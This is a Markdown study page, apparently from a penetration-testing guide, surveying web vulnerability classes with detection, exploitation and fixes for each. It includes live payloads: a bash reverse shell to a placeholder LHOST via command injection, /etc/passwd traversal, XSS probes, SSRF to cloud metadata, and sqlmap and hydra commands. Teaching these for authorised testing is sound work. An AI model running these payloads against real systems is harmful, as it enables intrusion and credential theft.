---
title: Web vulnerabilities
parent: Concepts
---

# Web vulnerabilities
{: .no_toc }

The web app is the single most common way onto a box. This is the field guide to the classes that matter — what each one *is*, how to find it, how it turns into a shell, and how it's fixed.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> Test only applications you own or are authorised to assess. The payloads below are illegal against anyone else's site.

## The one idea underneath all of them

Almost every web vulnerability is the same mistake wearing different clothes: **untrusted input is treated as trusted code or commands.** A value the user controls ends up in a SQL query, an OS command, an HTML page, a file path or a server request — somewhere it was never meant to steer. Keep that lens and the whole list below becomes variations on a theme.

## SQL injection (SQLi)

Your input reaches a database query unescaped, so you can change the query's meaning.

- **Find it:** add a `'` to a parameter and watch for an error or changed behaviour. `' OR '1'='1` on a login is the classic.
- **Exploit:** `UNION SELECT` to pull other tables; blind/boolean and time-based variants when there's no visible output. In MySQL, `LOAD_FILE()` / `INTO OUTFILE` can read/write files → sometimes a webshell. Stacked queries on MSSQL can reach `xp_cmdshell` for RCE.
- **Automate:** `sqlmap -u "...?id=1" --batch --dbs` (but understand the manual version first).
- **Fix:** parameterised queries / prepared statements. Never string-concatenate input into SQL.

→ Full breakdown of the payloads and every SQLi type: [SQL injection deep-dive](sql-injection).

## Cross-site scripting (XSS)

Your input is reflected into a page and runs as JavaScript in *another user's* browser.

- **Types:** *reflected* (in the response to a crafted request), *stored* (saved and served to everyone), *DOM-based* (client-side JS mishandles input).
- **Find it:** `<script>alert(1)</script>` or `"><img src=x onerror=alert(1)>`; see if it executes.
- **Exploit:** steal session cookies, make actions as the victim, keylog, or pivot to admin. In a pentest it's often a path to an admin session rather than a server shell.
- **Fix:** context-aware output encoding, a strong Content-Security-Policy, `HttpOnly` cookies.

## Command injection

Your input is passed to an OS shell, so you can append your own commands.

- **Find it:** append a separator + command to a param that looks like it shells out (a ping tool, a converter): `; id`, `| id`, `&& id`, `` `id` ``, `$(id)`.
- **Exploit:** straight to a reverse shell — `; bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'`. This is often the fastest foothold there is.
- **Fix:** don't call the shell with user input; use language APIs and strict allow-lists.

## File inclusion (LFI / RFI)

The app includes a file whose path you control.

- **LFI (local):** read files on the server — `?page=../../../../etc/passwd`. Escalate to RCE via log poisoning, PHP wrappers (`php://filter` to read source, `data://`/`expect://` to execute), or session files.
- **RFI (remote):** the app fetches a URL you supply — point it at your own PHP payload for instant RCE (needs permissive config).
- **Fix:** allow-list the includable files; never build a path from raw input.

## File upload

An upload feature accepts a file it shouldn't, and that file is reachable and executed.

- **Exploit:** upload a webshell (`shell.php`) and browse to it. Bypass weak filters with double extensions (`.php.jpg`), alternate extensions (`.phtml`, `.php5`), content-type spoofing, or magic-byte tricks.
- **Fix:** validate type by content, store uploads outside the webroot, randomise names, never serve them as executable.

## Server-side request forgery (SSRF)

You make the *server* send a request to somewhere of your choosing.

- **Exploit:** reach internal-only services (`http://127.0.0.1:...`), scan the internal network, or hit cloud metadata endpoints (`http://169.254.169.254/`) to steal credentials.
- **Fix:** allow-list outbound destinations, block internal ranges and metadata IPs.

## Broken access control (IDOR & friends)

The app checks *authentication* (who you are) but not *authorisation* (whether you may).

- **Exploit (IDOR):** change an identifier — `/invoice?id=1001` → `1002` — and read someone else's data. Or reach `/admin` with no role check.
- **Fix:** enforce authorisation server-side on every object and action; don't trust client-supplied IDs or hidden fields.

## Authentication & session flaws

- **Weak/default creds** — try `admin:admin`, product defaults, and creds you looted elsewhere (reuse is rampant).
- **Brute force** — `hydra` against a login form; watch for lockout.
- **Session issues** — predictable tokens, missing logout invalidation, tokens in the URL.
- **Fix:** rate-limiting + MFA, strong random session tokens, `Secure`/`HttpOnly` cookies.

## Less common, high impact

| Class | The gist | Payoff |
|:------|:---------|:-------|
| **XXE** | XML parser processes external entities | File read, SSRF |
| **Insecure deserialization** | App deserializes attacker data | Often direct RCE |
| **SSTI** | Input hits a template engine | `{{7*7}}` → 49 → RCE |
| **Open redirect** | App redirects to a user-supplied URL | Phishing, token theft |

## The workflow

1. **Fingerprint** the stack and the *exact* version (`whatweb`, headers, `searchsploit`).
2. **Map** every input — params, forms, headers, cookies, upload fields.
3. **Probe** each with the class-appropriate marker (`'`, `<script>`, `;id`, `../`).
4. **Confirm**, then escalate toward a shell or an admin session.
5. **Pivot** with whatever you looted (creds, source code, tokens).

{: .lesson }
> The highest-value habits are boring: read the page source and `robots.txt`, brute-force directories, and pin the software version. An embarrassing number of boxes fall to a known exploit or a config file left in the webroot — no clever payload required.

→ Copy-paste payloads: [Cheatsheet → Web exploitation](../cheatsheet#web-exploitation) · reference: [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
